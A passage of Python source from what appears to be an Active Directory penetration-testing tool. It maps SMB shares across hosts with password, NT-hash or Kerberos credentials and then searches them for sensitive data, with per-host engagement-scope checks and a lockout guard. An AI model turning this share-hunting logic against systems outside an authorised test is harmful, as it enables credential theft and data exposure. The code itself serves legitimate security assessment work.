    domain: str | None,
    hosts: list[str],
    shares: list[str],
    share_map: dict[str, dict[str, str]] | None,
) -> list[tuple[str, str]]:
    """Resolve the host/share targets of a share mapping, review or download.

    The one place every (host, share) pair handed to the share reader is built,
    so the engagement scope is applied here (the share reader asks the scope
    again per host before contacting it), and a pair on an excluded host is
    never built.
    ``shell`` and ``domain`` are required so no caller can skip the scope.
    """
    mapped_before = isinstance(share_map, dict) and bool(share_map)
    hosts, share_map = _share_targets_in_scope(
        shell, domain=domain, hosts=hosts, share_map=share_map, what="SMB share hunt"
    )
    if mapped_before and not share_map:
        # Every mapped host is outside the scope: nothing to target. Never fall
        # back to the hosts x shares cross-product below for that reason.
        return []
    targets: list[tuple[str, str]] = []
    seen: set[tuple[str, str]] = set()

    if isinstance(share_map, dict):
        for host, host_shares in share_map.items():
            host_name = str(host or "").strip()
            if not host_name or not isinstance(host_shares, dict):
                continue
            for share, perms in host_shares.items():
                share_name = str(share or "").strip()
                perms_text = str(perms or "").strip().lower()
                if (
                    not share_name
                    or _is_globally_excluded_mapping_share(share_name)
                    # Include any share with READ or WRITE access — WRITE implies
                    # READ on Windows, and the share_map may store "READ_WRITE"
                    # or "WRITE" for shares with write access.
                    or not any(p in perms_text for p in ("read", "write"))
                ):
                    continue
                key = (host_name.lower(), share_name.lower())
                if key in seen:
                    continue
                seen.add(key)
                targets.append((host_name, share_name))

    if targets:
        return targets

    for host in hosts:
        host_name = str(host or "").strip()
        if not host_name:
            continue
        for share in shares:
            share_name = str(share or "").strip()
            if not share_name or _is_globally_excluded_mapping_share(share_name):
                continue
            key = (host_name.lower(), share_name.lower())
            if key in seen:
                continue
            seen.add(key)
            targets.append((host_name, share_name))
    return targets



def _normalize_sensitive_data_method_for_smb_auth(
    shell: Any,
    *,
    domain: str | None,
    username: str | None,
    password: str | None = None,
    selected_method: str | None,
) -> str | None:
    """Return the share analysis method to run for the current SMB auth material.

    The aiosmb share reader serves every SMB auth mode (password, NT hash,
    Kerberos ticket, guest and null session), so the selected method runs as
    chosen.
    """
    del shell, domain, username, password
    return selected_method


def _slugify_token(token: str) -> str:
    """Return a filesystem-safe token for output folder naming."""
    slug = re.sub(r"[^a-zA-Z0-9_.-]+", "_", token or "").strip("_")
    return slug or "unknown"


# ---------------------------------------------------------------------------
# Native SMB share-tree walk — replaces the retired NetExec ``spider_plus``
# module. Reuses the same aiosmb recursive-walk primitive
# (``SMBDirectory.list_r``) the DPAPI / GPP / CTF collectors use, seeded by the
# shares the collector / share-view already enumerated (no re-enumeration, no
# subprocess). It writes the SAME per-host JSON artifact spider_plus produced
# (``{share: {relative_path: {size, ctime_epoch, mtime_epoch, atime_epoch}}}``),
# so ``ShareMappingService.merge_spider_plus_run`` and the entire downstream
# post-mapping sensitive-data workflow are unchanged. The ``spider_plus`` name
# survives ONLY as the on-disk storage-bucket / JSON-schema identifier.
# ---------------------------------------------------------------------------

# Bounded traversal for enterprise-scale share trees: a generous depth plus a
# per-host file cap and per-share / per-host time budget so one pathological
# share can never starve the sweep.
_SHARE_TREE_WALK_MAX_DEPTH = 12
_SHARE_TREE_WALK_MAX_FILES_PER_HOST = 20000
_SHARE_TREE_WALK_PER_SHARE_TIMEOUT_SECONDS = 180.0
_SHARE_TREE_WALK_PER_HOST_TIMEOUT_SECONDS = 900.0


def _epoch_seconds_str(value: Any) -> str:
    """Format an SMB FILETIME datetime into spider_plus-compatible epoch text."""
    try:
        if value is None:
            return ""
        return str(int(value.timestamp()))
    except Exception:  # noqa: BLE001
        return ""


def _resolve_share_tree_walk_credential(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> tuple[str, str, bool]:
    """Resolve the effective ``(username, credential, is_anonymous)`` for the walk.

    Mirrors the auth normalisation the retired ``_build_spider_plus_auth`` did:
    ``null`` -> anonymous null session; a guest sign-in (the guest alias or the
    guest transport name, with an empty password) -> the configured guest
    transport principal; everything else passes through.
    """
    lowered = username.strip().lower()
    if lowered == "null":
        return "", "", True
    if is_guest_sign_in_request(username, password, shell=shell, domain=domain):
        return resolve_smb_guest_username(shell=shell, domain=domain), "", True
    return username, password, False


async def _native_walk_host_share_tree(
    *,
    connection: Any,
    host: str,
    shares: list[str],
    max_depth: int,
    max_files: int,
    per_share_timeout: float,
) -> tuple[dict[str, dict[str, dict[str, str]]], int]:
    """Recursively walk one host's shares and return spider_plus-shaped metadata."""
    import asyncio

    from aiosmb.commons.interfaces.directory import SMBDirectory

    host_payload: dict[str, dict[str, dict[str, str]]] = {}
    files_seen = 0

    for share in shares:
        share_name = str(share or "").strip().strip("\\/")
        if not share_name:
            continue
        uncroot = f"\\\\{host}\\{share_name}"
        files_map: dict[str, dict[str, str]] = {}

        async def _walk_share(unc: str, dest: dict[str, dict[str, str]]) -> None:
            nonlocal files_seen
            try:
                root_dir = SMBDirectory.from_uncpath(unc)
            except Exception as exc:  # noqa: BLE001
                print_info_debug(
                    "share-tree walk from_uncpath failed for "
                    f"{mark_sensitive(unc, 'path')}: {type(exc).__name__}"
                )
                return
            async for path, otype, err in root_dir.list_r(connection, depth=max_depth):
                if files_seen >= max_files:
                    return
                if err is not None or otype != "file":
                    continue
                relative_path = (
                    str(getattr(path, "fullpath", "") or "")
                    .replace("\\", "/")
                    .strip("/")
                )
                if not relative_path:
                    continue
                if is_globally_excluded_smb_relative_path(relative_path):
                    continue
                dest[relative_path] = {
                    "size": _format_size_human(int(getattr(path, "size", 0) or 0)),
                    "ctime_epoch": _epoch_seconds_str(
                        getattr(path, "creation_time", None)
                    ),
                    "mtime_epoch": _epoch_seconds_str(
                        getattr(path, "last_write_time", None)
                    ),
                    "atime_epoch": _epoch_seconds_str(
                        getattr(path, "last_access_time", None)
                    ),
                }
                files_seen += 1

        try:
            await asyncio.wait_for(
                _walk_share(uncroot, files_map), timeout=per_share_timeout
            )
        except asyncio.TimeoutError:
            print_info_debug(
                "share-tree walk exceeded the per-share time budget on "
                f"{mark_sensitive(uncroot, 'path')} "
                f"({per_share_timeout:.0f}s); keeping partial results"
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                "share-tree walk error on "
                f"{mark_sensitive(uncroot, 'path')}: {type(exc).__name__}"
            )

        if files_map:
            host_payload[share_name] = files_map
        if files_seen >= max_files:
            break

    return host_payload, files_seen


async def _native_build_share_tree_host_json(
    shell: Any,
    *,
    domain: str,
    hosts: list[str],
    shares: list[str],
    username: str,
    password: str,
    share_map: dict[str, dict[str, str]] | None,
    run_output_dir: str,
    timeout: int = 30,
) -> dict[str, Any]:
    """Walk every host's readable shares natively and write per-host JSON files.

    Produces the exact per-host ``{host}.json`` artifact
    ``ShareMappingService.merge_spider_plus_run`` consumes. Authenticates as a
    single principal across many hosts, so the credential is pre-minted ONCE via
    ``resolve_sweep_credential`` (domain-lockout / AS-REQ scale safety); a failed
    pre-mint aborts the sweep instead of spraying the secret per host.
    """
    import asyncio

    from adscan_internal.cli.smb_shares_view import _build_smb_config_for_host
    from adscan_internal.services.smb_transport import smb_machine_with_fallback
    from adscan_internal.services.sweep_credential import resolve_sweep_credential
    from adscan_internal.workspaces import write_json_file

    os.makedirs(run_output_dir, exist_ok=True)

    eff_user, eff_cred, is_anonymous = _resolve_share_tree_walk_credential(
        shell, domain=domain, username=username, password=password
    )

    # Mass-auth sweep: pre-mint one TGT and reuse the ccache across all hosts.
    if not is_anonymous and eff_user and eff_cred:
        is_hash = bool(
            callable(getattr(shell, "is_hash", None)) and shell.is_hash(eff_cred)
        )
        sweep = resolve_sweep_credential(
            shell,
            domain=domain,
            username=eff_user,
            password=None if is_hash else eff_cred,
            nt_hash=eff_cred if is_hash else None,
        )
        if sweep.aborted:
            return {
                "host_json_files": 0,
                "aborted": True,
                "abort_reason": sweep.abort_reason or "credential pre-mint failed",
            }
        if sweep.ccache_path:
            eff_cred = sweep.ccache_path

    host_json_files = 0
    walked_hosts = 0
    total_files = 0

    # The hosts passed the engagement scope when the mapping started. A walk
    # can take minutes per host, so each host is asked about again right before
    # it is connected to; a host kept out is not walked and gets no map.
    walk_gate = host_contact_gate(
        shell,
        [str(host or "").strip() for host in hosts if str(host or "").strip()],
        surface=_SHARE_SCOPE_SURFACE,
        what="SMB share mapping",
        domain=str(domain or "").strip() or None,
    )

    for host in hosts:
        host_key = str(host or "").strip()
        if not host_key:
            continue
        if not await asyncio.to_thread(walk_gate.admits, host_key):
            continue

        walk_shares: list[str] = []
        if isinstance(share_map, dict):
            host_shares = share_map.get(host_key)
            if isinstance(host_shares, dict) and host_shares:
                walk_shares = _filter_shares_by_global_mapping_exclusions(
                    list(host_shares.keys())
                )
        if not walk_shares:
            walk_shares = list(shares)
        if not walk_shares:
            continue

        try:
            config = _build_smb_config_for_host(
                shell=shell,
                domain=domain,
                target_host=host_key,
                timeout=timeout,
                username_override=eff_user,
                credential_override=eff_cred,
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                "share-tree walk could not build SMB config for "
                f"{mark_sensitive(host_key, 'hostname')}: {type(exc).__name__}"
            )
            continue

        async def _drive(cfg: Any, target: str, tgt_shares: list[str]):
            async with smb_machine_with_fallback(cfg) as machine:
                return await _native_walk_host_share_tree(
                    connection=machine.connection,
                    host=target,
                    shares=tgt_shares,
                    max_depth=_SHARE_TREE_WALK_MAX_DEPTH,
                    max_files=_SHARE_TREE_WALK_MAX_FILES_PER_HOST,
                    per_share_timeout=_SHARE_TREE_WALK_PER_SHARE_TIMEOUT_SECONDS,
                )

        try:
            host_payload, files_seen = await asyncio.wait_for(
                _drive(config, host_key, walk_shares),
                timeout=_SHARE_TREE_WALK_PER_HOST_TIMEOUT_SECONDS,
            )
        except asyncio.TimeoutError:
            print_info_debug(
                "share-tree walk exceeded the per-host time budget on "
                f"{mark_sensitive(host_key, 'hostname')}"
            )
            continue
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                "share-tree walk failed to connect to "
                f"{mark_sensitive(host_key, 'hostname')}: {type(exc).__name__}"
            )
            continue

        walked_hosts += 1
        total_files += files_seen
        if host_payload:
            write_json_file(
                os.path.join(run_output_dir, f"{host_key}.json"), host_payload
            )
            host_json_files += 1

    return {
        "host_json_files": host_json_files,
        "walked_hosts": walked_hosts,
        "total_files": total_files,
        "outside_scope_hosts": len(walk_gate.held),
        "aborted": False,
    }


def run_smb_share_tree_mapping_with_spider_plus(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    username: str,
    password: str,
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    selected_method: str | None = None,
    run_post_mapping_workflow: bool = True,
) -> bool:
    """Walk hosts' readable shares natively and consolidate into one map JSON.

    The engine is a native aiosmb recursive walk (the retired NetExec
    ``spider_plus`` subprocess). ``spider_plus`` remains only as the on-disk
    storage-bucket / JSON-schema identifier for backward compatibility.
    """

    from adscan_internal.services.share_mapping_service import ShareMappingService

    shares = _filter_shares_by_global_mapping_exclusions(shares)
    share_map = _filter_share_map_by_global_mapping_exclusions(share_map)
    hosts, share_map = _share_targets_in_scope(
        shell, domain=domain, hosts=hosts, share_map=share_map, what="SMB share mapping"
    )

    if not hosts:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(
            f"No SMB hosts available for share-tree mapping in domain {marked_domain}."
        )
        return False
    if not shares:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(
            "No SMB shares eligible for share-tree mapping after applying global "
            f"exclusions in {marked_domain}."
        )
        return False

    workspace_cwd = shell._get_workspace_cwd()
    spider_plus_root_abs = domain_path(
        workspace_cwd,
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "spider_plus",
    )
    run_id = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    run_folder = f"{run_id}_{_slugify_token(username)}"
    run_output_abs = os.path.join(spider_plus_root_abs, "runs", run_folder)
    os.makedirs(run_output_abs, exist_ok=True)
    run_output_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "spider_plus",
        "runs",
        run_folder,
    )
    aggregate_map_abs = os.path.join(spider_plus_root_abs, "share_tree_map.json")
    aggregate_map_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "spider_plus",
        "share_tree_map.json",
    )

    marked_domain = mark_sensitive(domain, "domain")
    marked_username = mark_sensitive(username, "user")
    marked_output_rel = mark_sensitive(run_output_rel, "path")
    marked_aggregate_rel = mark_sensitive(aggregate_map_rel, "path")

    print_operation_header(
        "SMB Share Tree Mapping (native walk)",
        details={
            "Domain": marked_domain,
            "Principal": marked_username,
            "Hosts": str(len(hosts)),
            "Readable Shares": str(len(shares)),
            "Engine": "Native aiosmb recursive walk",
            "Download Mode": "Metadata only",
            "Run Output": marked_output_rel,
            "Aggregate JSON": marked_aggregate_rel,
        },
        icon="🕸️",
    )

    try:
        walk_summary = run_on_new_loop(
            _native_build_share_tree_host_json(
                shell,
                domain=domain,
                hosts=hosts,
                shares=shares,
                username=username,
                password=password,
                share_map=share_map,
                run_output_dir=run_output_abs,
            )
        )
        if walk_summary.get("aborted"):
            print_error(
                "Native SMB share-tree walk aborted before authenticating: "
                f"{walk_summary.get('abort_reason', 'credential pre-mint failed')}."
            )
            return False

        service = ShareMappingService()
        principal_label = f"{domain}\\{username}"
        summary = service.merge_spider_plus_run(
            domain=domain,
            principal=principal_label,
            run_id=run_id,
            run_output_dir=run_output_abs,
            aggregate_map_path=aggregate_map_abs,
            requested_hosts=hosts,
            requested_shares=shares,
            host_share_permissions=share_map,
        )
        host_json_count = int(summary.get("host_json_files", 0))
        merged_files = int(summary.get("merged_file_entries", 0))

        if host_json_count == 0:
            print_warning(
                "No share-tree host metadata files were generated. "
                "The consolidated mapping file was still updated."
            )
        else:
            print_success(
                f"SMB share mapping updated with {host_json_count} host file(s) and "
                f"{merged_files} file metadata entries."
            )
        print_info(f"Consolidated SMB share tree map saved to {marked_aggregate_rel}.")
        if run_post_mapping_workflow:
            try:
                _run_post_mapping_sensitive_data_workflow(
                    shell,
                    domain=domain,
                    aggregate_map_abs=aggregate_map_abs,
                    aggregate_map_rel=aggregate_map_rel,
                    shares=shares,
                    hosts=hosts,
                    share_map=share_map,
                    triage_username=username,
                    triage_password=password,
                    selected_method=selected_method,
                )
            except Exception as triage_exc:  # noqa: BLE001
                telemetry.capture_exception(triage_exc)
                print_exception(exception=triage_exc)
                print_warning(
                    "SMB share mapping completed, but post-mapping sensitive-data analysis "
                    "failed and was skipped."
                )
                print_warning_debug(
                    "Post-mapping sensitive-data analysis failure: "
                    f"{type(triage_exc).__name__}: {triage_exc}"
                )
                print_warning_debug(traceback.format_exc())
        return True
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_error("Error while executing native SMB share-tree mapping.")
        print_exception(show_locals=False, exception=exc)
        print_error_debug(traceback.format_exc())
        return False


def run_smb_share_tree_mapping_with_share_reader(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    username: str,
    password: str,
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    selected_method: str | None = None,
    run_post_mapping_workflow: bool = True,
) -> bool:
    """Map share trees with the aiosmb share reader into one domain map JSON.

    The map lives in the domain's ``smb/rclone/`` folder: the folder name is a
    storage identifier kept from the retired rclone backend, so earlier
    workspaces, the web's tree parser and the provenance resolver keep reading
    it (the same rule as the ``spider_plus`` names).
    """
    from adscan_internal.cli.share_read_session import (  # noqa: PLC0415
        prepare_share_read_session,
    )
    from adscan_internal.services.share_tree_mapping_service import (  # noqa: PLC0415
        ShareTreeMappingService,
    )
    from adscan_internal.services.share_mapping_service import ShareMappingService
    from adscan_internal.workspaces import read_json_file

    review_all_names = _share_review_reads_every_file_name(selected_method)
    shares = _filter_shares_by_global_mapping_exclusions(shares)
    share_map = _filter_share_map_by_global_mapping_exclusions(share_map)
    hosts, share_map = _share_targets_in_scope(
        shell, domain=domain, hosts=hosts, share_map=share_map, what="SMB share mapping"
    )

    if not hosts:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(
            f"No SMB hosts available for share mapping in domain {marked_domain}."
        )
        return False
    if not shares:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(
            "No SMB shares eligible for share mapping after applying global "
            f"exclusions in {marked_domain}."
        )
        return False

    workspace_cwd = shell._get_workspace_cwd()
    rclone_root_abs = domain_path(
        workspace_cwd,
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
    )
    aggregate_map_abs = os.path.join(rclone_root_abs, "share_tree_map.json")
    aggregate_map_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "share_tree_map.json",
    )

    target_pairs = _resolve_share_host_share_targets(
        shell=shell,
        domain=domain,
        hosts=hosts,
        shares=shares,
        share_map=share_map,
    )
    mapping_mode = _resolve_smb_mapping_mode(shell)
    expected_cache_metadata = _build_smb_rclone_mapping_cache_metadata(
        domain=domain,
        username=username,
        hosts=hosts,
        shares=shares,
        share_map=share_map,
    )
    marked_domain = mark_sensitive(domain, "domain")
    marked_username = mark_sensitive(username, "user")
    marked_aggregate_rel = mark_sensitive(aggregate_map_rel, "path")

    if mapping_mode in {_SMB_MAPPING_MODE_REUSE, _SMB_MAPPING_MODE_AUTO} and os.path.exists(aggregate_map_abs):
        from adscan_internal.services.windows_loot_cache_service import try_use_mapping_cache

        def _smb_loader() -> "tuple[int, dict] | None":
            data = read_json_file(aggregate_map_abs)
            ok, reason, _ = _is_smb_rclone_mapping_cache_compatible(
                cache_payload=data, expected_metadata=expected_cache_metadata,
            )
            if ok and review_all_names and (
                isinstance(data, dict) and data.get("retention") == "candidate_files"
            ):
                # A map that kept candidate files only cannot serve the AI
                # review, which triages every file name.
                ok, reason = False, "map holds candidate files only"
            if not ok:
                print_info_debug(
                    f"Cached SMB share mapping not compatible: reason={reason} "
                    f"path={marked_aggregate_rel} "
                    f"mapping_mode={mark_sensitive(mapping_mode, 'text')}"
                )
                return None
            entry_count = _count_smb_mapping_file_entries(
                cache_payload=data, hosts=hosts, shares=shares, share_map=share_map,
            )
            return entry_count, data

        force_reuse = mapping_mode == _SMB_MAPPING_MODE_REUSE
        if force_reuse:
            # Forced reuse: bypass prompt, just load if compatible.
            import contextlib
            _smb_data: dict | None = None
            with contextlib.suppress(Exception):
                _r = _smb_loader()
                if _r:
                    _smb_data = _r[1]
            if _smb_data is not None:
                print_info(
                    "Using cached SMB share mapping from "
                    f"{marked_aggregate_rel} because reuse was forced."
                )
                if run_post_mapping_workflow:
                    _run_post_mapping_sensitive_data_workflow(
                        shell,
                        domain=domain,
                        aggregate_map_abs=aggregate_map_abs,
                        aggregate_map_rel=aggregate_map_rel,
                        shares=shares,
                        hosts=hosts,
                        share_map=share_map,
                        triage_username=username,
                        triage_password=password,
                        selected_method=selected_method,
                    )
                return True
        else:
            cached = try_use_mapping_cache(
                shell,
                manifest_path=aggregate_map_abs,
                transport_label="SMB",
                loader=_smb_loader,
            )
            if cached is not None:
                print_info(
                    "Using cached SMB share mapping from "
                    f"{marked_aggregate_rel}."
                )
                if run_post_mapping_workflow:
                    _run_post_mapping_sensitive_data_workflow(
                        shell,
                        domain=domain,
                        aggregate_map_abs=aggregate_map_abs,
                        aggregate_map_rel=aggregate_map_rel,
                        shares=shares,
                        hosts=hosts,
                        share_map=share_map,
                        triage_username=username,
                        triage_password=password,
                        selected_method=selected_method,
                    )
                return True
    elif mapping_mode == _SMB_MAPPING_MODE_REFRESH and os.path.exists(
        aggregate_map_abs
    ):
        print_info(
            "Cached SMB share mapping exists at "
            f"{marked_aggregate_rel}, but refresh mode forces a new mapping."
        )

    run_id = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    run_folder = f"{run_id}_{_slugify_token(username)}"
    run_output_abs = os.path.join(rclone_root_abs, "runs", run_folder)
    os.makedirs(run_output_abs, exist_ok=True)
    run_output_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "runs",
        run_folder,
    )
    marked_output_rel = mark_sensitive(run_output_rel, "path")

    print_operation_header(
        "SMB Share Tree Mapping",
        details={
            "Domain": marked_domain,
            "Principal": marked_username,
            "Hosts": str(len(hosts)),
            "Readable Shares": str(len(shares)),
            "Targets": str(len(target_pairs)),
            "Run Output": marked_output_rel,
            "Aggregate JSON": marked_aggregate_rel,
            "Cache Policy": mark_sensitive(mapping_mode, "text"),
        },
        icon="🧭",
    )

    try:
        session = prepare_share_read_session(
            shell, domain=domain, username=username, password=password
        )
        if session.aborted:
            print_warning(f"Skipping the SMB share mapping: {session.abort_reason}.")
            return False
        mapping_service = ShareTreeMappingService()
        service = ShareMappingService()
        principal_label = f"{domain}\\{username}"
        held_outcomes: dict[str, Any] = {}

        def _generate(stage: Any) -> dict[str, Any]:
            result = mapping_service.generate_host_metadata_json(
                shell=shell,
                session=session,
                run_output_dir=run_output_abs,
                host_share_targets=target_pairs,
                stage=stage,
                keep_all_file_names=review_all_names,
            )
            held_outcomes.update(result.get("share_outcomes") or {})
            return result

        def _merge() -> dict[str, Any]:
            return service.merge_spider_plus_run(
                domain=domain,
                principal=principal_label,
                run_id=run_id,
                run_output_dir=run_output_abs,
                aggregate_map_path=aggregate_map_abs,
                requested_hosts=hosts,
                requested_shares=shares,
                host_share_permissions=share_map,
                share_outcomes=held_outcomes,
                candidates_only=not review_all_names,
                all_file_names=review_all_names,
            )

        mapping_result, summary, _stopped = _run_share_mapping_stage(
            shell,
            domain=domain,
            total=len(target_pairs),
            generate=_generate,
            merge=_merge,
            aggregate_map_abs=aggregate_map_abs,
        )
        if mapping_result is None or summary is None:
            print_warning(
                "The share mapping stopped before its result could be "
                "consolidated. The report states the shares it did not reach."
            )
            return False
        host_json_count = int(summary.get("host_json_files", 0))
        merged_files = int(summary.get("merged_file_entries", 0))
        mapped_shares = int(mapping_result.get("mapped_shares", 0))
        partial_targets = int(mapping_result.get("partial_targets", 0))
        failed_targets = int(mapping_result.get("failed_targets", 0))

        if host_json_count == 0:
            print_warning(
                "The share mapping found no host metadata files to consolidate. "
                "Verify SMB permissions and target paths."
            )
        else:
            print_success(
                f"Share mapping updated with {host_json_count} host file(s), "
                f"{mapped_shares} mapped share(s), and {merged_files} candidate file entries."
            )
        if partial_targets > 0:
            print_warning_debug(
                "share mapping kept partial listings: "
                f"partial_targets={partial_targets} total_targets={len(target_pairs)}"
            )
        if failed_targets > 0:
            print_warning_debug(
                "share mapping targets failed: "
                f"failed_targets={failed_targets} total_targets={len(target_pairs)}"
            )
        print_info(f"Consolidated SMB share tree map saved to {marked_aggregate_rel}.")
        if run_post_mapping_workflow:
            _run_post_mapping_sensitive_data_workflow(
                shell,
                domain=domain,
                aggregate_map_abs=aggregate_map_abs,
                aggregate_map_rel=aggregate_map_rel,
                shares=shares,
                hosts=hosts,
                share_map=share_map,
                triage_username=username,
                triage_password=password,
                selected_method=selected_method,
            )
        return True
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_error("Error while mapping SMB shares.")
        print_exception(show_locals=False, exception=exc)
        print_error_debug(traceback.format_exc())
        return False


def _run_post_mapping_sensitive_data_workflow(
    shell: Any,
    *,
    domain: str,
    aggregate_map_abs: str,
    aggregate_map_rel: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    triage_username: str | None = None,
    triage_password: str | None = None,
    selected_method: str | None = None,
) -> None:
    """Run the post-mapping sensitive-data search through the share reader."""
    from adscan_internal.services.ai_backend_availability_service import (
        AIBackendAvailabilityService,
    )

    del aggregate_map_abs, aggregate_map_rel
    availability = AIBackendAvailabilityService().get_availability()
    hosts_count = len(hosts)
    shares_count = len(shares)
    print_info_debug(
        "Post-mapping AI availability: "
        f"configured={availability.configured} enabled={availability.enabled} "
        f"provider={availability.provider} reason={availability.reason}"
    )

    if selected_method is None:
        selected_method = _select_post_mapping_sensitive_data_method(
            shell=shell,
            ai_configured=availability.configured,
            domain=domain,
            username=triage_username,
            password=triage_password,
        )
    selected_method = canonical_share_analysis_method(selected_method)
    _capture_post_mapping_sensitive_data_telemetry(
        shell=shell,
        stage="selected",
        method=(selected_method or "skip"),
        outcome="method_selected" if selected_method else "skipped_by_user",
        ai_configured=availability.configured,
        ai_provider=availability.provider,
        ai_reason=availability.reason,
        hosts_count=hosts_count,
        shares_count=shares_count,
    )
    if selected_method is None:
        print_info("Post-mapping sensitive-data analysis skipped by user.")
        return

    if selected_method not in DETERMINISTIC_SHARE_ANALYSIS_METHODS:
        marked_method = mark_sensitive(selected_method, "text")
        print_warning(
            f"Unsupported sensitive-data analysis method selected: {marked_method}."
        )
        return

    marked_method = mark_sensitive(selected_method, "text")
    print_info_debug(f"Post-mapping sensitive-data method selected: {marked_method}")
    deterministic_result = _run_selected_deterministic_share_scan(
        shell=shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=triage_username or "",
        password=triage_password or "",
        selected_method=selected_method,
        ai_configured=availability.configured,
    )

    if deterministic_result.get("sign_in_refused"):
        # Nothing ran: the lockout guard withheld the sign-in. Not a completion.
        outcome = "sign_in_withheld_by_lockout_guard"
    elif deterministic_result.get("completed"):
        outcome = f"{selected_method}_completed"
    else:
        outcome = f"{selected_method}_incomplete"

    _capture_post_mapping_sensitive_data_telemetry(
        shell=shell,
        stage="completed",
        method=selected_method,
        outcome=outcome,
        ai_configured=availability.configured,
        ai_provider=availability.provider,
        ai_reason=availability.reason,
        hosts_count=hosts_count,
        shares_count=shares_count,
        deterministic_executed=True,
        ai_attempted=bool(deterministic_result.get("ai_attempted")),
        ai_success=deterministic_result.get("ai_success"),
        fallback_used=False,
    )


def _resolve_default_deterministic_share_analysis_method(
    shell: Any,
    *,
    domain: str | None = None,
    username: str | None = None,
    password: str | None = None,
) -> str:
    """The deterministic share analysis method for the active scan policy."""
    del password, domain, username
    if policy_settings.runs_full_assessment(shell):
        return SHARE_ANALYSIS_METHOD_MAPPED
    return SHARE_ANALYSIS_METHOD_DIRECT


def _resolve_deterministic_backend_from_method(selected_method: str) -> str:
    """The internal backend id of one deterministic share analysis method."""
    if canonical_share_analysis_method(selected_method) == SHARE_ANALYSIS_METHOD_MAPPED:
        return _SHARE_BACKEND_MAPPED
    return _SHARE_BACKEND_DIRECT


def _run_selected_deterministic_share_scan(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    selected_method: str,
    ai_configured: bool = False,
) -> dict[str, Any]:
    """Run the deterministic share scan through the share reader.

    The share reader is the only transport, so an incomplete run is reported
    as such: there is no second transport to fall back to.
    """
    backend = _resolve_deterministic_backend_from_method(selected_method)
    executed_backends: list[str] = []

    # The lockout guard's answer for this sign-in is asked ONCE, before the
    # scan starts. A refusal is a decision about the sign-in, so it ends the
    # analysis.
    sign_in_refusal = _share_analysis_sign_in_refusal(
        shell, domain=domain, username=username, password=password
    )
    if sign_in_refusal:
        print_warning(f"Share analysis not run: {sign_in_refusal}")
        return {
            "completed": False,
            "fallback_used": False,
            "executed_backends": executed_backends,
            "ai_attempted": False,
            "ai_success": None,
            "sign_in_refused": True,
            "sign_in_refusal": sign_in_refusal,
        }

    executed_backends.append(backend)
    result = _run_post_mapping_deterministic_share_scan_with_backend(
        shell=shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
        backend=backend,
        ai_configured=ai_configured,
    )
    if not isinstance(result, dict):
        result = {"completed": bool(result), "ai_attempted": False, "ai_success": None}
    completed = bool(result.get("completed"))
    if not completed:
        print_warning("The share analysis did not complete.")
    return {
        "completed": completed,
        "fallback_used": False,
        "executed_backends": executed_backends,
        "ai_attempted": bool(result.get("ai_attempted")),
        "ai_success": result.get("ai_success"),
    }


def _capture_post_mapping_sensitive_data_telemetry(
    *,
    shell: Any,
    stage: str,
    method: str,
    outcome: str,
    ai_configured: bool,
    ai_provider: str,
    ai_reason: str,
    hosts_count: int,
    shares_count: int,
    deterministic_executed: bool = False,
    ai_attempted: bool = False,
    ai_success: bool | None = None,
    fallback_used: bool = False,
) -> None:
    """Capture telemetry event for post-mapping sensitive-data workflow."""
    properties: dict[str, Any] = {
        "stage": stage,
        "method": method,
        "outcome": outcome,
        "ai_configured": ai_configured,
        "ai_provider": ai_provider,
        "ai_reason": ai_reason,
        "hosts_count": hosts_count,
        "shares_count": shares_count,
        "deterministic_executed": deterministic_executed,
        "ai_attempted": ai_attempted,
        "fallback_used": fallback_used,
        "auto_mode": bool(getattr(shell, "auto", False)),
        "workspace_type": str(getattr(shell, "type", "") or "").strip().lower()
        or "unknown",
    }
    if ai_success is not None:
        properties["ai_success"] = ai_success
    telemetry.capture("smb_sensitive_data_analysis", properties)


def _run_post_mapping_deterministic_share_scan(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
) -> dict[str, Any]:
    """Run deterministic share secret search via selected backend."""
    return _run_post_mapping_deterministic_share_scan_with_backend(
        shell=shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
        backend=_resolve_deterministic_backend_from_method(
            _resolve_default_deterministic_share_analysis_method(
                shell,
                domain=domain,
                username=username,
                password=password,
            )
        ),
    )


def _run_post_mapping_deterministic_share_scan_with_backend(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    backend: str,
    ai_configured: bool = False,
) -> dict[str, Any]:
